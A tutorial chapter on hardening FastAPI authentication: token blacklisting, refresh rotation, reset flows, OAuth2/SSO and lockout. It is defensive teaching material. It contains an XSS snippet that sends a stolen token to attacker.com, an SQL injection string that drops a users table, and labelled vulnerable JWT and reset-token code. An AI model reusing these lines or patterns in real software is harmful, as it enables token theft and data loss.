# 🔴 Advanced — Production Authentication

> **Target:** Harden your authentication system for real-world production environments.
> **Time estimate:** 8–12 hours
> **Prerequisites:** Phase 6 Easy + Intermediate, Redis basics

---

## Table of Contents

1. [Token Blacklisting with Redis](#1-token-blacklisting-with-redis)
2. [Refresh Token Rotation — Preventing Replay Attacks](#2-refresh-token-rotation--preventing-replay-attacks)
3. [Password Reset Flow](#3-password-reset-flow)
4. [Email Verification Flow](#4-email-verification-flow)
5. [Multi-Device Login Tracking](#5-multi-device-login-tracking)
6. [OAuth2 Overview — Authorization Code Flow](#6-oauth2-overview--authorization-code-flow)
7. [OpenID Connect (OIDC)](#7-openid-connect-oidc)
8. [SSO and SAML Overview](#8-sso-and-saml-overview)
9. [Security Hardening Checklist](#9-security-hardening-checklist)
10. [Account Lockout and Rate Limiting](#10-account-lockout-and-rate-limiting)
11. [Audit Logging](#11-audit-logging)
12. [Common Security Mistakes — Advanced Edition](#12-common-security-mistakes--advanced-edition)

---

## 1. Token Blacklisting with Redis

### The Problem

JWTs are stateless — the server doesn't track them. If a user's account is compromised or they report their token stolen, you can't invalidate an access token before it expires naturally.

**Scenario:**
> Alice's laptop is stolen at 9:00 AM. She reports it. Her access token expires at 9:15 AM. For 15 minutes, the thief can access all her data.

For most apps, 15 minutes of exposure is acceptable. But for sensitive systems (HR, healthcare, banking), you need immediate revocation.

### Solution: Redis Blacklist

When a token should be revoked (logout, security incident, admin disable), add its JWT ID (`jti`) to a Redis set with the same TTL as the token.

```
token revoked  →  SETEX jti:<jti> <remaining_ttl> "1"
request comes  →  EXISTS jti:<jti>
                   YES → reject with 401
                   NO  → allow request
```

### Implementation

```python
# auth/blacklist.py
import redis.asyncio as redis
from datetime import datetime, timedelta

# Redis connection
redis_client = redis.from_url(
    "redis://localhost:6379",
    encoding="utf-8",
    decode_responses=True,
)

async def blacklist_token(jti: str, expires_at: datetime) -> None:
    """
    Add a token's JTI to the Redis blacklist.
    
    The key expires automatically at the same time as the token —
    no cleanup needed, Redis handles it.
    
    Args:
        jti: The JWT ID claim from the token.
        expires_at: When the token expires (from the exp claim).
    """
    remaining_seconds = int((expires_at - datetime.utcnow()).total_seconds())
    if remaining_seconds > 0:
        await redis_client.setex(
            f"blacklisted_token:{jti}",
            remaining_seconds,
            "1"
        )

async def is_token_blacklisted(jti: str) -> bool:
    """
    Check if a token has been blacklisted.
    
    Args:
        jti: The JWT ID claim from the token.
    
    Returns:
        True if the token is blacklisted, False if it's valid.
    """
    result = await redis_client.exists(f"blacklisted_token:{jti}")
    return bool(result)

async def blacklist_all_user_tokens(user_id: str) -> None:
    """
    Invalidate ALL active tokens for a user.
    
    When a user's account is compromised or they change their password,
    all existing tokens should be invalidated.
    
    Implementation: store a "password changed at" timestamp.
    Tokens issued before this timestamp are rejected.
    """
    await redis_client.set(
        f"user_password_changed:{user_id}",
        datetime.utcnow().isoformat(),
        ex=60 * 60 * 24 * 7  # Keep for 7 days (refresh token max lifetime)
    )

async def was_token_issued_after_password_change(
    user_id: str,
    token_issued_at: datetime
) -> bool:
    """Check if a token was issued before the last password change."""
    changed_at_str = await redis_client.get(f"user_password_changed:{user_id}")
    if not changed_at_str:
        return True  # No password change recorded — token is valid
    
    changed_at = datetime.fromisoformat(changed_at_str)
    return token_issued_at > changed_at  # Token valid only if issued AFTER change
```

### Updated get_current_user with Blacklist Check

```python
# auth/dependencies.py (updated)
from auth.blacklist import is_token_blacklisted, was_token_issued_after_password_change

async def get_current_user(
    token: Annotated[str, Depends(oauth2_scheme)],
    db: AsyncSession = Depends(get_db),
) -> User:
    credentials_exception = HTTPException(
        status_code=status.HTTP_401_UNAUTHORIZED,
        detail="Could not validate credentials.",
        headers={"WWW-Authenticate": "Bearer"},
    )

    try:
        payload = decode_access_token(token)
        user_id = payload.get("sub")
        jti = payload.get("jti")
        iat = payload.get("iat")
        
        if not user_id:
            raise credentials_exception
    except JWTError:
        raise credentials_exception

    # Check Redis blacklist (only if jti is present in token)
    if jti and await is_token_blacklisted(jti):
        raise credentials_exception

    # Check if token was issued before password change
    if iat:
        token_issued_at = datetime.utcfromtimestamp(iat)
        if not await was_token_issued_after_password_change(user_id, token_issued_at):
            raise credentials_exception

    # Load user from database
    repo = UserRepository(db)
    user = await repo.get_by_id(UUID(user_id))

    if user is None or not user.is_active:
        raise credentials_exception

    return user
```

---

## 2. Refresh Token Rotation — Preventing Replay Attacks

### The Attack Scenario

Without token rotation:
```
1. Attacker steals Alice's refresh token
2. Alice continues using her token, gets new access tokens
3. Attacker ALSO uses the stolen token to get new access tokens
4. Both Alice and the attacker have valid access tokens
5. Attacker maintains access indefinitely — Alice has no idea
```

### The Solution: Single-Use Refresh Tokens

```
1. Alice refreshes: old_token → invalidated, new_token issued
2. Attacker tries old_token → "Token already used!" alert
3. System detects possible theft → revoke ALL user tokens → force re-login
```

```python
# auth/router.py — enhanced refresh endpoint
@router.post("/refresh", response_model=TokenResponse)
async def refresh_tokens(
    data: RefreshRequest,
    db: AsyncSession = Depends(get_db),
) -> TokenResponse:
    invalid_error = HTTPException(
        status_code=status.HTTP_401_UNAUTHORIZED,
        detail="Invalid or expired refresh token.",
    )

    try:
        payload = decode_refresh_token(data.refresh_token)
    except JWTError:
        raise invalid_error

    user_id = payload.get("sub")
    if not user_id:
        raise invalid_error

    # Find token in DB
    from sqlalchemy import select
    token_hash = hashlib.sha256(data.refresh_token.encode()).hexdigest()
    result = await db.execute(
        select(RefreshToken).where(RefreshToken.token_hash == token_hash)
    )
    stored_token = result.scalar_one_or_none()

    # CRITICAL: Check if token was already used (rotation attack detection)
    if not stored_token:
        # Token not found — may have been rotated away
        # This could mean token replay attack!
        # Security decision: revoke all tokens for this user
        await _revoke_all_user_refresh_tokens(UUID(user_id), db)
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Security violation detected. Please log in again.",
        )

    if stored_token.revoked_at is not None:
        # Token was already revoked — REPLAY ATTACK detected!
        # Revoke all tokens for this user as a safety measure
        await _revoke_all_user_refresh_tokens(UUID(user_id), db)
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Security violation detected. Please log in again.",
        )

    if stored_token.expires_at < datetime.utcnow():
        raise invalid_error

    # Load user
    repo = UserRepository(db)
    user = await repo.get_by_id(UUID(user_id))
    if not user or not user.is_active:
        raise invalid_error

    # ROTATION: Revoke the used token
    stored_token.revoked_at = datetime.utcnow()
    await db.flush()

    # Issue new access AND refresh tokens
    primary_role = user.roles[0].name if user.roles else "user"
    
    new_access_token = create_access_token(
        user_id=user.id,
        role=primary_role,
        company_id=user.company_id,
    )
    
    jti = str(uuid4())
    new_refresh_token = create_refresh_token(user_id=user.id, jti=jti)
    new_token_hash = hashlib.sha256(new_refresh_token.encode()).hexdigest()
    
    db.add(RefreshToken(
        user_id=user.id,
        token_hash=new_token_hash,
        expires_at=datetime.utcnow() + timedelta(days=settings.REFRESH_TOKEN_EXPIRE_DAYS),
        device_info=stored_token.device_info,
        ip_address=stored_token.ip_address,
    ))

    return TokenResponse(
        access_token=new_access_token,
        refresh_token=new_refresh_token,
        token_type="bearer",
        expires_in=settings.ACCESS_TOKEN_EXPIRE_MINUTES * 60,
    )


async def _revoke_all_user_refresh_tokens(user_id: UUID, db: AsyncSession) -> None:
    """Revoke all active refresh tokens for a user."""
    from sqlalchemy import update
    await db.execute(
        update(RefreshToken)
        .where(RefreshToken.user_id == user_id, RefreshToken.revoked_at.is_(None))
        .values(revoked_at=datetime.utcnow())
    )
    await db.flush()
```

---

## 3. Password Reset Flow

Password reset is a common attack vector. Implement it securely.

### Security Requirements

1. **Secure token** — cryptographically random, not predictable
2. **Short expiry** — 15 minutes to 1 hour maximum
3. **Single use** — token is invalidated after use
4. **No username enumeration** — always say "if email exists, we sent a link"
5. **Rate limiting** — prevent spam (see section 10)

```python
# models.py — Password reset token model
class PasswordResetToken(Base):
    __tablename__ = "password_reset_tokens"

    id: Mapped[uuid.UUID] = mapped_column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    user_id: Mapped[uuid.UUID] = mapped_column(UUID(as_uuid=True), ForeignKey("users.id"), nullable=False)
    # Store HASH of the token, not the token itself
    token_hash: Mapped[str] = mapped_column(Text, nullable=False, unique=True)
    expires_at: Mapped[datetime] = mapped_column(DateTime(timezone=True), nullable=False)
    used_at: Mapped[Optional[datetime]] = mapped_column(DateTime(timezone=True), nullable=True)
    created_at: Mapped[datetime] = mapped_column(DateTime(timezone=True), default=datetime.utcnow)
```

```python
# auth/router.py — Password reset endpoints

@router.post("/forgot-password", status_code=status.HTTP_202_ACCEPTED)
async def forgot_password(
    data: ForgotPasswordRequest,
    db: AsyncSession = Depends(get_db),
) -> dict[str, str]:
    """
    Initiate password reset.
    
    ALWAYS returns the same response regardless of whether the email exists.
    This prevents email enumeration attacks.
    """
    # Always return 202 — don't leak whether email exists
    response = {"message": "If that email is registered, you will receive a reset link."}

    repo = UserRepository(db)
    user = await repo.get_by_email(data.email.lower(), company_id=None)  # type: ignore

    if not user or not user.is_active:
        return response  # Return same response — don't reveal if user exists

    # Generate cryptographically secure token
    raw_token = secrets.token_urlsafe(32)  # 256 bits of entropy
    token_hash = hashlib.sha256(raw_token.encode()).hexdigest()

    # Invalidate any existing reset tokens for this user
    from sqlalchemy import update as sql_update
    await db.execute(
        sql_update(PasswordResetToken)
        .where(
            PasswordResetToken.user_id == user.id,
            PasswordResetToken.used_at.is_(None),
        )
        .values(used_at=datetime.utcnow())  # Mark as used (invalidate)
    )

    # Store new reset token (hashed)
    db.add(PasswordResetToken(
        user_id=user.id,
        token_hash=token_hash,
        expires_at=datetime.utcnow() + timedelta(minutes=30),  # 30 minutes
    ))
    await db.flush()

    # Send email with raw token (the hash stays in DB, raw token in email only)
    reset_url = f"https://yourapp.com/reset-password?token={raw_token}"
    # await email_service.send_password_reset(user.email, reset_url)
    
    return response


@router.post("/reset-password")
async def reset_password(
    data: ResetPasswordRequest,
    db: AsyncSession = Depends(get_db),
) -> dict[str, str]:
    """
    Complete password reset using the token from email.
    
    Security:
    - Validates token exists and hasn't expired or been used
    - Marks token as used (single use!)
    - Invalidates ALL existing sessions (force re-login everywhere)
    """
    invalid_error = HTTPException(
        status_code=status.HTTP_400_BAD_REQUEST,
        detail="Invalid or expired reset token.",
    )

    # Find the token by hash
    token_hash = hashlib.sha256(data.token.encode()).hexdigest()
    from sqlalchemy import select
    result = await db.execute(
        select(PasswordResetToken).where(
            PasswordResetToken.token_hash == token_hash,
            PasswordResetToken.used_at.is_(None),
            PasswordResetToken.expires_at > datetime.utcnow(),
        )
    )
    reset_token = result.scalar_one_or_none()

    if not reset_token:
        raise invalid_error

    # Mark token as used FIRST (prevent race condition)
    reset_token.used_at = datetime.utcnow()
    await db.flush()

    # Update password
    new_hash = hash_password(data.new_password)
    from sqlalchemy import update as sql_update
    await db.execute(
        sql_update(User)
        .where(User.id == reset_token.user_id)
        .values(password_hash=new_hash, updated_at=datetime.utcnow())
    )

    # Invalidate ALL refresh tokens (force re-login everywhere)
    await _revoke_all_user_refresh_tokens(reset_token.user_id, db)
    
    # Blacklist all active access tokens (Redis)
    await blacklist_all_user_tokens(str(reset_token.user_id))

    return {"message": "Password updated successfully. Please log in with your new password."}
```

---

## 4. Email Verification Flow

```python
@router.post("/send-verification")
async def send_verification_email(
    current_user: User = Depends(get_current_active_user),
    db: AsyncSession = Depends(get_db),
) -> dict[str, str]:
    """Send or resend email verification link."""
    if current_user.is_verified:
        return {"message": "Email is already verified."}

    # Generate verification token
    raw_token = secrets.token_urlsafe(32)
    token_hash = hashlib.sha256(raw_token.encode()).hexdigest()

    # Store in Redis (simpler than a DB table for this use case)
    await redis_client.setex(
        f"email_verify:{token_hash}",
        60 * 60 * 24,  # 24 hours
        str(current_user.id),
    )

    verify_url = f"https://yourapp.com/verify-email?token={raw_token}"
    # await email_service.send_verification(current_user.email, verify_url)

    return {"message": "Verification email sent."}


@router.post("/verify-email")
async def verify_email(
    token: str,
    db: AsyncSession = Depends(get_db),
) -> dict[str, str]:
    """Mark email as verified using the token from the verification email."""
    token_hash = hashlib.sha256(token.encode()).hexdigest()
    
    user_id = await redis_client.get(f"email_verify:{token_hash}")
    if not user_id:
        raise HTTPException(status_code=400, detail="Invalid or expired verification link.")

    # Mark user as verified
    from sqlalchemy import update as sql_update
    await db.execute(
        sql_update(User)
        .where(User.id == UUID(user_id))
        .values(is_verified=True, updated_at=datetime.utcnow())
    )

    # Delete used token from Redis
    await redis_client.delete(f"email_verify:{token_hash}")

    return {"message": "Email verified successfully!"}
```

---

## 5. Multi-Device Login Tracking

```python
# models.py (already in models.py) — RefreshToken has device_info and ip_address

# auth/router.py — Enhanced login to capture device info
from fastapi import Request

@router.post("/login", response_model=TokenResponse)
async def login(
    request: Request,                                  # Access headers
    form_data: OAuth2PasswordRequestForm = Depends(),
    db: AsyncSession = Depends(get_db),
) -> TokenResponse:
    # ... auth logic ...
    
    # Capture device info for session tracking
    user_agent = request.headers.get("User-Agent", "Unknown")
    ip_address = request.client.host if request.client else "Unknown"
    
    db.add(RefreshToken(
        user_id=user.id,
        token_hash=token_hash,
        expires_at=...,
        device_info=user_agent[:255],   # Truncate to column limit
        ip_address=ip_address,
    ))
    # ...


# Get all active sessions for a user
@router.get("/sessions")
async def get_active_sessions(
    current_user: User = Depends(get_current_active_user),
    db: AsyncSession = Depends(get_db),
) -> list[dict]:
    """Return all active login sessions for the current user."""
    from sqlalchemy import select
    result = await db.execute(
        select(RefreshToken).where(
            RefreshToken.user_id == current_user.id,
            RefreshToken.revoked_at.is_(None),
            RefreshToken.expires_at > datetime.utcnow(),
        ).order_by(RefreshToken.created_at.desc())
    )
    sessions = result.scalars().all()
    return [
        {
            "id": str(s.id),
            "device": s.device_info,
            "ip": s.ip_address,
            "created_at": s.created_at.isoformat(),
            "expires_at": s.expires_at.isoformat(),
        }
        for s in sessions
    ]


# Revoke a specific session
@router.delete("/sessions/{session_id}")
async def revoke_session(
    session_id: UUID,
    current_user: User = Depends(get_current_active_user),
    db: AsyncSession = Depends(get_db),
) -> dict[str, str]:
    """Revoke a specific login session (logout from one device)."""
    from sqlalchemy import select
    result = await db.execute(
        select(RefreshToken).where(
            RefreshToken.id == session_id,
            RefreshToken.user_id == current_user.id,  # Must own the session!
        )
    )
    session = result.scalar_one_or_none()
    if not session:
        raise HTTPException(status_code=404, detail="Session not found.")
    
    session.revoked_at = datetime.utcnow()
    return {"message": "Session revoked."}
```

---

## 6. OAuth2 Overview — Authorization Code Flow

OAuth2 allows users to log in with a third-party provider (Google, GitHub, Microsoft) without sharing their password with your app.

### The Authorization Code Flow

```
┌──────┐    ┌───────────────┐    ┌─────────────────────┐    ┌────────────────┐
│ User │    │  Your App     │    │  OAuth Provider     │    │  Your Backend  │
│      │    │  (Frontend)   │    │  (Google, GitHub)   │    │                │
└──┬───┘    └──────┬────────┘    └──────────┬──────────┘    └───────┬────────┘
   │               │                         │                       │
   │  Click "Login with Google"              │                       │
   │──────────────►│                         │                       │
   │               │                         │                       │
   │               │  Redirect to:           │                       │
   │               │  accounts.google.com    │                       │
   │               │  /o/oauth2/auth         │                       │
   │               │  ?client_id=...         │                       │
   │               │  &redirect_uri=...      │                       │
   │               │  &scope=openid email    │                       │
   │◄──────────────│                         │                       │
   │               │                         │                       │
   │  User logs into Google, consents        │                       │
   │─────────────────────────────────────────►                       │
   │               │                         │                       │
   │  Redirect back with ?code=AUTH_CODE    │                       │
   │◄─────────────────────────────────────────                       │
   │               │                         │                       │
   │  Send code to backend                   │                       │
   │──────────────────────────────────────────────────────────────►  │
   │               │                         │                       │
   │               │                         │  Exchange code for    │
   │               │                         │  tokens               │
   │               │                         │◄──────────────────────│
   │               │                         │                       │
   │               │                         │  Return access_token  │
   │               │                         │  + id_token          │
   │               │                         │──────────────────────►│
   │               │                         │                       │
   │               │                         │  Use access_token to  │
   │               │                         │  call /userinfo       │
   │               │                         │◄──────────────────────│
   │               │                         │                       │
   │               │                         │  Return user info     │
   │               │                         │  {email, name, ...}   │
   │               │                         │──────────────────────►│
   │               │                         │                       │
   │               │                         │  Create/find user,    │
   │               │                         │  issue your own JWT   │
   │◄──────────────────────────────────────────────────────────────── │
```

### Why Use OAuth2?

- **No password management** — users log in with trusted providers
- **Better security** — Google/Microsoft handle 2FA, breach detection
- **Better UX** — users already have accounts
- **Trust** — users trust Google more than your startup

```python
# Example using authlib for OAuth2 integration
# pip install authlib httpx

from authlib.integrations.starlette_client import OAuth
from fastapi import Request

oauth = OAuth()
oauth.register(
    name="google",
    client_id="YOUR_GOOGLE_CLIENT_ID",
    client_secret="YOUR_GOOGLE_CLIENT_SECRET",
    server_metadata_url="https://accounts.google.com/.well-known/openid-configuration",
    client_kwargs={"scope": "openid email profile"},
)

@router.get("/oauth/google")
async def google_login(request: Request):
    """Redirect user to Google's login page."""
    redirect_uri = "http://localhost:8000/auth/oauth/google/callback"
    return await oauth.google.authorize_redirect(request, redirect_uri)

@router.get("/oauth/google/callback")
async def google_callback(request: Request, db: AsyncSession = Depends(get_db)):
    """Handle Google's redirect with the authorization code."""
    token = await oauth.google.authorize_access_token(request)
    user_info = token.get("userinfo")
    
    # Find or create user in your database
    repo = UserRepository(db)
    # Use email as lookup (Google guarantees verified emails)
    # ... create/find user, issue your own JWT ...
    
    return {"message": "Logged in via Google", "email": user_info["email"]}
```

---

## 7. OpenID Connect (OIDC)

OpenID Connect is an identity layer built ON TOP of OAuth2. OAuth2 handles authorization; OIDC adds authentication.

**OAuth2 alone answers:** "Can this app access the user's Gmail?"
**OIDC adds:** "Who is this user? Here's their identity."

OIDC adds:
- **ID Token** — a JWT containing the user's identity (`sub`, `email`, `name`)
- **UserInfo endpoint** — `/userinfo` API to get user details
- **Discovery document** — `/.well-known/openid-configuration` for auto-configuration
- **Standard scopes** — `openid`, `email`, `profile`, `address`, `phone`

When you see "Login with Google/Microsoft/GitHub", that's OIDC.

---

## 8. SSO and SAML Overview

### Single Sign-On (SSO)

SSO allows users to authenticate once and gain access to multiple applications.

```
Without SSO:                   With SSO (OIDC-based):
                               
User opens App A               User opens App A
→ Logs in                      → Redirected to Identity Provider (Okta, Azure AD)
                               → Logs in ONCE
User opens App B               
→ Logs in again                User opens App B
                               → Redirected to Identity Provider
User opens App C               → Already logged in! Redirects back immediately
→ Logs in again
```

SSO providers your company might use: Okta, Azure Active Directory, Ping Identity, Auth0.

### SAML (Security Assertion Markup Language)

SAML is an older XML-based protocol (2002) for SSO, still widely used in enterprise environments.

```
SP (Service Provider)    ←→    IdP (Identity Provider)
Your App                        Okta / Azure AD / ADFS

1. User tries to access your app
2. Your app (SP) redirects to IdP with SAML Request
3. User logs into IdP (if not already)
4. IdP sends SAML Response (XML) with user assertions
5. Your app validates the XML signature
6. User is logged in
```

SAML vs OIDC:
| | SAML | OIDC |
|-|------|------|
| Format | XML | JSON (JWT) |
| Age | 2002 | 2014 |
| Complexity | High | Low |
| Mobile-friendly | No | Yes |
| Common use | Enterprise, legacy | Modern apps, APIs |

---

## 9. Security Hardening Checklist

### Storage of Tokens

```python
# ❌ BAD — Refresh tokens stored in plain text
db.add(RefreshToken(token=raw_refresh_token))

# ✅ CORRECT — Store hash only
token_hash = hashlib.sha256(raw_refresh_token.encode()).hexdigest()
db.add(RefreshToken(token_hash=token_hash))
# The actual token is sent to the user; we only ever store the hash
```

### HttpOnly Cookies vs localStorage

**localStorage vulnerabilities:**
```javascript
// If your app has any XSS vulnerability, attacker can run:
const token = localStorage.getItem("access_token");
fetch("https://attacker.com/steal?token=" + token);
// Access token stolen!
```

**HttpOnly Cookies (can't be accessed by JavaScript):**
```python
# FastAPI: set HttpOnly, Secure, SameSite cookies
from fastapi.responses import JSONResponse
from fastapi import Response

@router.post("/login")
async def login(response: Response, ...):
    # ...
    response.set_cookie(
        key="refresh_token",
        value=refresh_token_str,
        httponly=True,          # Cannot be read by JavaScript!
        secure=True,            # Only sent over HTTPS
        samesite="strict",      # Prevents CSRF
        max_age=7 * 24 * 60 * 60,  # 7 days in seconds
        path="/auth/refresh",   # Only sent to refresh endpoint
    )
```

**The debate:**
- Use **HttpOnly cookies** for refresh tokens — they're CSRF-vulnerable but XSS-safe
- Use **memory (not localStorage)** for access tokens — lost on page refresh but XSS-safe
- Never store tokens in localStorage if you handle sensitive data

### CSRF Protection for Cookie-Based Auth

```python
# If using cookies, add CSRF protection
from fastapi_csrf_protect import CsrfProtect
from pydantic import BaseModel

class CsrfSettings(BaseModel):
    secret_key: str = "your-csrf-secret"

@CsrfProtect.load_config
def get_csrf_config():
    return CsrfSettings()

@router.post("/login")
async def login(csrf_protect: CsrfProtect = Depends()):
    await csrf_protect.validate_csrf(request)
    # ...
```

---

## 10. Account Lockout and Rate Limiting

### Account Lockout After Failed Attempts

```python
# auth/lockout.py
import redis.asyncio as redis

redis_client = redis.from_url("redis://localhost:6379", decode_responses=True)

MAX_FAILED_ATTEMPTS = 5
LOCKOUT_DURATION_SECONDS = 15 * 60  # 15 minutes

async def check_account_lockout(email: str) -> None:
    """
    Raise HTTPException if account is locked due to too many failed attempts.
    """
    key = f"login_failures:{email.lower()}"
    failures = await redis_client.get(key)
    
    if failures and int(failures) >= MAX_FAILED_ATTEMPTS:
        ttl = await redis_client.ttl(key)
        raise HTTPException(
            status_code=status.HTTP_429_TOO_MANY_REQUESTS,
            detail=f"Account temporarily locked. Try again in {ttl // 60} minutes.",
        )

async def record_failed_login(email: str) -> int:
    """
    Record a failed login attempt. Returns current failure count.
    """
    key = f"login_failures:{email.lower()}"
    count = await redis_client.incr(key)
    if count == 1:
        # Set expiry on first failure
        await redis_client.expire(key, LOCKOUT_DURATION_SECONDS)
    return count

async def clear_failed_logins(email: str) -> None:
    """
    Clear failed login counter on successful login.
    """
    await redis_client.delete(f"login_failures:{email.lower()}")


# Updated login endpoint with lockout
@router.post("/login", response_model=TokenResponse)
async def login(form_data: OAuth2PasswordRequestForm = Depends(), db: AsyncSession = Depends(get_db)):
    email = form_data.username.lower()
    
    # Check lockout BEFORE any DB queries (fast fail)
    await check_account_lockout(email)
    
    user = await repo.get_by_email(email, company_id=None)
    
    if not user or not verify_password(form_data.password, user.password_hash):
        # Record failure regardless of whether user exists (prevent timing attacks)
        count = await record_failed_login(email)
        if count >= MAX_FAILED_ATTEMPTS:
            raise HTTPException(
                status_code=status.HTTP_429_TOO_MANY_REQUESTS,
                detail="Too many failed attempts. Account locked for 15 minutes.",
            )
        raise HTTPException(status_code=401, detail="Invalid email or password.")
    
    # Clear failures on success
    await clear_failed_logins(email)
    
    # ... rest of login ...
```

### Rate Limiting the Login Endpoint

```python
# Using slowapi (pip install slowapi)
from slowapi import Limiter, _rate_limit_exceeded_handler
from slowapi.util import get_remote_address
from slowapi.errors import RateLimitExceeded

limiter = Limiter(key_func=get_remote_address)
app.state.limiter = limiter
app.add_exception_handler(RateLimitExceeded, _rate_limit_exceeded_handler)

@router.post("/login")
@limiter.limit("10/minute")   # Max 10 login attempts per minute per IP
async def login(request: Request, ...):
    ...

@router.post("/forgot-password")
@limiter.limit("3/hour")      # Max 3 password reset requests per hour per IP
async def forgot_password(request: Request, ...):
    ...
```

---

## 11. Audit Logging

Record security-relevant events to detect attacks and meet compliance requirements.

```python
# models.py — Audit log model
class AuditLog(Base):
    __tablename__ = "audit_logs"

    id: Mapped[uuid.UUID] = mapped_column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    user_id: Mapped[Optional[uuid.UUID]] = mapped_column(UUID(as_uuid=True), ForeignKey("users.id", ondelete="SET NULL"), nullable=True)
    event_type: Mapped[str] = mapped_column(String(100), nullable=False)
    event_data: Mapped[Optional[dict]] = mapped_column(JSONB, nullable=True)
    ip_address: Mapped[Optional[str]] = mapped_column(String(45), nullable=True)
    user_agent: Mapped[Optional[str]] = mapped_column(String(500), nullable=True)
    created_at: Mapped[datetime] = mapped_column(DateTime(timezone=True), default=datetime.utcnow, index=True)


# auth/audit.py
from sqlalchemy.ext.asyncio import AsyncSession

async def log_auth_event(
    db: AsyncSession,
    event_type: str,
    user_id: Optional[uuid.UUID] = None,
    ip_address: Optional[str] = None,
    user_agent: Optional[str] = None,
    data: Optional[dict] = None,
) -> None:
    """
    Record an authentication event.
    
    Events to log:
    - login_success, login_failed, login_locked
    - logout, token_refresh
    - password_changed, password_reset_requested, password_reset_completed
    - email_verified
    - account_created, account_disabled
    - role_assigned, role_removed
    """
    log = AuditLog(
        event_type=event_type,
        user_id=user_id,
        ip_address=ip_address,
        user_agent=user_agent,
        event_data=data,
    )
    db.add(log)
    # Don't flush — let the parent transaction handle it


# Usage in login endpoint:
await log_auth_event(
    db,
    event_type="login_success",
    user_id=user.id,
    ip_address=request.client.host,
    user_agent=request.headers.get("User-Agent"),
    data={"email": user.email},
)
```

---

## 12. Common Security Mistakes — Advanced Edition

### 🚨 Mistake 1: Algorithm Confusion Attack

```python
# ❌ VULNERABLE — accepts "none" algorithm!
payload = jwt.decode(token, key, algorithms=["HS256", "none"])

# Attack: attacker crafts token with alg:none header, no signature needed!
# All claims are accepted!

# ✅ ALWAYS specify exact algorithm(s) you accept
payload = jwt.decode(token, key, algorithms=["HS256"])  # Only HS256, nothing else
```

### 🚨 Mistake 2: Using HS256 with Public Keys

```python
# If you're sharing your public key (for RS256 token verification),
# never use HS256 — an attacker can take your public key and use it
# as the HMAC secret to forge tokens!

# ❌ Mixed algorithm systems are dangerous
# ✅ Use RS256 (asymmetric) when tokens must be verified by external services
```

### 🚨 Mistake 3: Timing Attacks on Token Comparison

```python
# ❌ VULNERABLE to timing attacks — comparison stops at first mismatch
if stored_token_hash == submitted_token_hash:
    ...

# ✅ Use constant-time comparison
import hmac
if hmac.compare_digest(stored_token_hash, submitted_token_hash):
    ...
```

### 🚨 Mistake 4: SQL Injection via User Input in Auth Queries

```python
# ❌ NEVER — SQL injection vulnerability
email = request.email  # Could be: "'; DROP TABLE users; --"
query = f"SELECT * FROM users WHERE email = '{email}'"

# ✅ ALWAYS use parameterized queries (SQLAlchemy ORM does this automatically)
result = await db.execute(select(User).where(User.email == request.email))
# SQLAlchemy handles parameterization — email is NEVER interpolated into SQL
```

### 🚨 Mistake 5: Weak Password Reset Token

```python
# ❌ BAD — predictable token (only 6 digits)
reset_token = str(random.randint(100000, 999999))
# Attacker can brute force 1 million combinations in seconds!

# ❌ BAD — based on user data, could be predicted
reset_token = hashlib.md5(f"{user.id}{user.email}".encode()).hexdigest()

# ✅ CORRECT — cryptographically random, 256 bits of entropy
import secrets
reset_token = secrets.token_urlsafe(32)  # 32 bytes = 256 bits, URL-safe encoding
```

### Security Hardening Summary

| Practice | Status |
|---------|--------|
| Passwords bcrypt-hashed (cost ≥ 12) | Required |
| Refresh tokens stored as SHA-256 hash | Required |
| Access tokens short-lived (≤ 15 min) | Required |
| JWT algorithm explicitly specified | Required |
| All errors use constant-time comparison | Required |
| Rate limiting on login endpoint | Required |
| Account lockout after N failures | Required |
| Refresh token rotation enabled | Required |
| HTTPS only in production | Required |
| No sensitive data in JWT payload | Required |
| Audit logging for all auth events | Recommended |
| Redis token blacklist for instant revocation | Recommended |
| HttpOnly cookies for refresh tokens | Recommended |
| CSRF protection if using cookies | Recommended |
| OAuth2/SSO for enterprise customers | Optional |
